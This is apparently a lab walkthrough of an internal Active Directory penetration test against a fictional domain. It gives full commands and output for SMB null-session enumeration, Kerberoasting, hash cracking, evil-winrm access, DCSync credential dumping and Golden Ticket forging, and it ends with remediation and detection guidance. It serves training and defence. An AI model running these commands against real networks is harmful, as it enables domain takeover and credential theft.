# Hackersmart-_lab_1
# HackerSmart Labs Walkthrough: Internal Active Directory Penetration Test — "Martini Bars"

**Lab:** HackerSmart Labs — Internal Black Box Pentest
**Target:** `10.1.80.146` (Domain Controller — `DC01.DRY.MARTINI.BARS`)
**Domain:** `DRY.MARTINI.BARS`
**Difficulty:** Medium
**Author:** ROSE
**Date:** [Date]

---

## 📋 Table of Contents

1. Lab Overview
2. Initial Reconnaissance
3. Enumeration
4. Initial Access — SMB Share Credential Leak
5. Kerberoasting — Service Account TGS Hash
6. Hash Cracking
7. Foothold — WinRM Shell
8. Privilege Escalation — Password Reuse
9. Domain Compromise — DCSync
10. Bonus — Golden Ticket
11. Attack Path Summary
12. Recommendations
13. Key Takeaways

---

## 1. Lab Overview

### Objective
An adult beverage company "Martini Bars" recently had a corporate breach. The compliance and risk team authorized an internal black box penetration test at one of their branch offices.

### Scope
- **Target:** Internal network (VPN access provided)
- **Credentials:** None (black box)
- **Test Type:** Internal Black Box Pentest

### Initial Access
The client provided VPN access to the internal network, but no credentials.

### Target Information
- **IP Address:** `10.1.80.146`
- **Hostname:** `DC01.DRY.MARTINI.BARS`
- **Domain:** `DRY.MARTINI.BARS`
- **OS:** Windows Server 2025 (Build 10.0.26100)

---

## 2. Initial Reconnaissance

### Nmap Service Scan 

```bash
nmap -sC -sV -T4 10.1.80.146

Output (Key Findings):
text

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0

Analysis:

    Port 53 (DNS): Domain name DRY.MARTINI.BARS

    Port 88 (Kerberos): AD authentication — Kerberoasting/AS-REP Roasting possible

    Port 389/3268 (LDAP): AD enumeration

    Port 445 (SMB): SMB signing enabled but not required — relay attack possible

    Port 3389 (RDP): Remote desktop access

    Port 5985 (WinRM): Remote management — credentials needed

Host Script Results:
text

smb2-security-mode:
  3.1.1:
    Message signing enabled but not required

Key Finding: SMB signing is enabled but not required — this opens the door for SMB relay attacks.
Full Port Scan
bash

nmap -p- -T4 10.1.80.146

Additional Ports:
text

9389/tcp open  adws
49664-52380/tcp open  unknown (dynamic RPC)

Analysis: Pure Domain Controller — no web apps or databases. Attack surface is AD services.
3. Enumeration
LDAP Anonymous Bind Test
bash

ldapsearch -x -H ldap://10.1.80.146 -b "DC=DRY,DC=MARTINI,DC=BARS" -s base

Result: Operations error — anonymous bind disabled.
DNS Zone Transfer Test
bash

dig axfr @10.1.80.146 DRY.MARTINI.BARS

Result: Transfer failed — AXFR blocked.
SMB Null Session — Shares Enumeration
bash

smbclient -L //10.1.80.146 -N

Output:
text

Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
notes           Disk      ⚠️ CUSTOM SHARE
SYSVOL          Disk      Logon server share

Key Finding: Custom share notes — likely intentionally created for the lab.
RPCClient — User Enumeration
bash

rpcclient -U "" -N 10.1.80.146 -c "enumdomusers"

Output:
text

user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[mprice] rid:[0x450]
user:[athena.t0] rid:[0x451]
user:[ATHENA_SVC] rid:[0x452]

Key Finding: ATHENA_SVC — service account (name suffix _SVC). Kerberoasting target.
Domain Password Policy
bash

rpcclient -U "" -N 10.1.80.146 -c "getdompwinfo"

Output:
text

min_password_length: 7
password_properties: 0x00000000

Analysis: No lockout threshold — password spraying is safe.
4. Initial Access — SMB Share Credential Leak
Accessing the notes Share
bash

smbclient //10.1.80.146/notes -N

text

smb: \> ls
  notes.txt                           A      129  Sat Jan 17 22:08:47 2026

Downloading notes.txt
text

smb: \> get notes.txt

Reading notes.txt
bash

cat notes.txt

Output:
text

- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*

Key Finding: Plaintext credentials in a world-readable SMB share — mprice:*martini*
Credential Validation
bash

smbclient //10.1.80.146/notes -U "DRY.MARTINI.BARS\mprice%*martini*"

Result: Successful authentication.
5. Kerberoasting — Service Account TGS Hash
Authenticated LDAP Enumeration (Attempt)
bash

ldapsearch -x -H ldap://10.1.80.146 -D "mprice@DRY.MARTINI.BARS" -w '*martini*' -b "DC=DRY,DC=MARTINI,DC=BARS" "(sAMAccountName=ATHENA_SVC)" servicePrincipalName sAMAccountName description

Result:
text

ldap_bind: Strong(er) authentication required (8)
"The server requires binds to turn on integrity checking if SSL\TLS are not already active"

Analysis: LDAP signing enforced (Windows Server 2025 default). LDAPS attempts also failed due to certificate issues.
Direct Kerberoasting — Bypass LDAP
bash

impacket-GetUserSPNs DRY.MARTINI.BARS/mprice:'*martini*' -dc-ip 10.1.80.146 -request

Output:
text

ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet             LastLogon  Delegation
---------------------------  ----------  ---------------------------------------------------------------  --------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-20 23:50:32.856622  <never>

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*$931d3ef795d76197889df7f9c5323007$...

Key Finding: ATHENA_SVC has SPN HTTP/athena.dry.martini.bars — Kerberoastable. TGS hash obtained.
6. Hash Cracking
Saving the Hash
bash

nano athena_hash.txt

Paste the $krb5tgs$23$... hash.
Hashcat — Crack TGS Hash
bash

hashcat -m 13100 athena_hash.txt ~/SecLists/Passwords/Leaked-Databases/rockyou.txt

Output (Cracked):
text

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$...:1dirtymartini

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Recovered........: 1/1 (100.00%) Digests

Key Finding: ATHENA_SVC password is 1dirtymartini
7. Foothold — WinRM Shell
WinRM Login as ATHENA_SVC
bash

evil-winrm -i 10.1.80.146 -u ATHENA_SVC -p '1dirtymartini'

Output:
text

Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\ATHENA_SVC\Documents> whoami
dry\athena_svc

Group Membership Check
text

*Evil-WinRM* PS C:\Users\ATHENA_SVC\Documents> whoami /groups

Key Groups:
text

BUILTIN\Remote Desktop Users                Alias
BUILTIN\Remote Management Users             Alias
BUILTIN\Pre-Windows 2000 Compatible Access  Alias

Analysis: Remote Management Users group → WinRM access. Remote Desktop Users → RDP access.
Privilege Check
text

*Evil-WinRM* PS C:\Users\ATHENA_SVC\Documents> whoami /priv

Privileges:
text

SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

Analysis: No SeImpersonatePrivilege — PrintSpoofer/GodPotato won't work directly. Need another path.
8. Privilege Escalation — Password Reuse
Testing Password Reuse on athena.t0
bash

evil-winrm -i 10.1.80.146 -u athena.t0 -p '1dirtymartini'

Output:
text

Info: Connection successful
*Evil-WinRM* PS C:\Users\athena.t0\Documents> whoami
dry\athena.t0

Key Finding: Password reuse — athena.t0 uses the same password 1dirtymartini.
Verifying Domain Admin Access
text

*Evil-WinRM* PS C:\Users\athena.t0\Documents> whoami /groups

Critical Groups:
text

BUILTIN\Administrators                     Alias
DRY\Domain Admins                          Group

Mandatory Label:
text

Mandatory Label\High Mandatory Level       Label

Domain Admins Verification
text

*Evil-WinRM* PS C:\Users\athena.t0\Documents> net group "Domain Admins" /domain

Output:
text

Members
-------------------------------------------------------------------------------
Administrator            athena.t0

Key Finding: athena.t0 is a Domain Admin. Full domain compromise achieved.
Privileges (Domain Admin)
text

SeDebugPrivilege                          Debug programs                     Enabled
SeBackupPrivilege                         Back up files and directories      Enabled
SeRestorePrivilege                        Restore files and directories      Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation Enabled

9. Domain Compromise — DCSync
DCSync Attack — krbtgt Hash
bash

impacket-secretsdump DRY.MARTINI.BARS/athena.t0:'1dirtymartini'@10.1.80.146 -just-dc-user krbtgt

Output:
text

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:b2679af0c2283eff6926eda9fcdac99c7bc2b118158df3934a33d5f4f50baed3
krbtgt:aes128-cts-hmac-sha1-96:bfb79c68ae71254e572fd65dd34f5b5c
krbtgt:0x17:22ebc290e67668629c8d0812662a9c51
[*] Cleaning up...

Key Finding: krbtgt hash obtained — final objective of the lab.

Krbtgt NTLM Hash: 22ebc290e67668629c8d0812662a9c51
10. Bonus — Golden Ticket
Domain SID Lookup
bash

impacket-lookupsid DRY.MARTINI.BARS/athena.t0:'1dirtymartini'@10.1.80.146

Output:
text

Domain SID: S-1-5-21-3716536509-2861296316-2740169710

Creating Golden Ticket
bash

impacket-ticketer -nthash 22ebc290e67668629c8d0812662a9c51 -domain-sid S-1-5-21-3716536509-2861296316-2740169710 -domain DRY.MARTINI.BARS -dc-ip 10.1.80.146 Administrator

Output: Administrator.ccache file created.
Using Golden Ticket
bash

export KRB5CCNAME=Administrator.ccache
impacket-psexec DRY.MARTINI.BARS/Administrator@DC01.DRY.MARTINI.BARS -k -no-pass

Result: Shell as Administrator on the Domain Controller.
11. Attack Path Summary
text

┌─────────────────────────────────────────────────────────────────────────────┐
│                          ATTACK PATH SUMMARY                                │
├─────────────────────────────────────────────────────────────────────────────┤
│                                                                             │
│  [1] SMB Null Session                                                       │
│      smbclient -L //10.1.80.146 -N                                          │
│      → Found custom share: "notes"                                          │
│                           │                                                 │
│                           ▼                                                 │
│  [2] Credential Leak in Share                                               │
│      smbclient //10.1.80.146/notes -N                                       │
│      get notes.txt → mprice:*martini*                                       │
│                           │                                                 │
│                           ▼                                                 │
│  [3] Kerberoasting                                                          │
│      impacket-GetUserSPNs DRY.MARTINI.BARS/mprice:'*martini*' \            │
│        -dc-ip 10.1.80.146 -request                                          │
│      → ATHENA_SVC TGS hash                                                  │
│                           │                                                 │
│                           ▼                                                 │
│  [4] Hash Cracking                                                          │
│      hashcat -m 13100 athena_hash.txt rockyou.txt                           │
│      → ATHENA_SVC:1dirtymartini                                             │
│                           │                                                 │
│                           ▼                                                 │
│  [5] WinRM Foothold                                                         │
│      evil-winrm -i 10.1.80.146 -u ATHENA_SVC -p '1dirtymartini'             │
│      → Shell as ATHENA_SVC (Remote Management Users)                        │
│                           │                                                 │
│                           ▼                                                 │
│  [6] Password Reuse                                                         │
│      evil-winrm -i 10.1.80.146 -u athena.t0 -p '1dirtymartini'              │
│      → Shell as athena.t0 (Domain Admin)                                    │
│                           │                                                 │
│                           ▼                                                 │
│  [7] DCSync                                                                 │
│      impacket-secretsdump DRY.MARTINI.BARS/athena.t0:'1dirtymartini' \      │
│        @10.1.80.146 -just-dc-user krbtgt                                    │
│      → krbtgt NTLM hash: 22ebc290e67668629c8d0812662a9c51                  │
│                           │                                                 │
│                           ▼                                                 │
│  [8] BONUS: Golden Ticket                                                   │
│      impacket-ticketer -nthash 22ebc290e67668629c8d0812662a9c51 \           │
│        -domain-sid S-1-5-21-... -domain DRY.MARTINI.BARS \                  │
│        -dc-ip 10.1.80.146 Administrator                                     │
│      → Persistent domain access                                             │
│                                                                             │
└─────────────────────────────────────────────────────────────────────────────┘

12. Recommendations
Critical Findings
#	Finding	Risk	Recommendation
1	Plaintext credentials in SMB share	Critical	Remove notes share; never store credentials in file shares; use password manager
2	Weak service account password	High	Enforce strong password policy (min 14 chars, complexity); rotate service account passwords regularly
3	Password reuse	Critical	Unique passwords per account; enforce via password policy
4	SMB signing not required	High	Enable "Require SMB signing" via Group Policy
5	No account lockout threshold	High	Configure account lockout (5 attempts, 30 min lockout)
6	Service account with SPN	High	Use Group Managed Service Accounts (gMSA); avoid SPN on user accounts
7	LDAP signing not fully enforced	Medium	Enforce LDAP signing and LDAPS across all DCs
8	krbtgt password not rotated	Critical	Rotate krbtgt password twice (with 10-hour gap) to invalidate Golden Tickets
Remediation Steps

    Immediate:

        Remove notes share and any other credential-containing shares

        Rotate mprice, ATHENA_SVC, athena.t0, and krbtgt passwords

        Enable account lockout policy

        Enable SMB signing enforcement

    Short-term:

        Implement Group Managed Service Accounts (gMSA) for services

        Deploy password manager for all users

        Conduct security awareness training on credential handling

    Long-term:

        Implement tiered administration model (Tier 0/1/2)

        Deploy Privileged Access Management (PAM)

        Regular penetration testing and vulnerability assessments

        Monitor for Kerberoasting and DCSync attacks (Event IDs 4769, 4662)

13. Key Takeaways
Lessons Learned

    SMB null sessions can leak sensitive data — always check custom shares

    Kerberoasting is still effective — service accounts often have weak passwords

    Password reuse is a critical vulnerability — one cracked password can lead to domain compromise

    WinRM is a powerful foothold — Remote Management Users group grants shell access

    DCSync is the ultimate goal — Domain Admin credentials allow dumping krbtgt hash

    Golden Ticket attacks are persistent — krbtgt hash allows creating unlimited Kerberos tickets

Tools Used
Tool	Purpose
nmap	Port scanning and service detection
smbclient	SMB share enumeration
rpcclient	AD user/group enumeration
impacket-GetUserSPNs	Kerberoasting
hashcat	Hash cracking
evil-winrm	WinRM shell access
impacket-secretsdump	DCSync attack
impacket-ticketer	Golden Ticket creation
impacket-psexec	Remote command execution
Defensive Countermeasures
Attack	Detection	Prevention
SMB Null Session	Monitor Event ID 4624 (Logon Type 3)	Disable null sessions
Kerberoasting	Monitor Event ID 4769 (TGS request with RC4)	Use AES; strong service account passwords
Password Reuse	Monitor failed logins	Enforce unique passwords
WinRM Access	Monitor Event ID 4624 (Logon Type 3)	Restrict Remote Management Users group
DCSync	Monitor Event ID 4662 (DS-Replication-Get-Changes)	Restrict Domain Admin privileges
Golden Ticket	Monitor Event ID 4769 (unusual TGT)	Rotate krbtgt password regularly
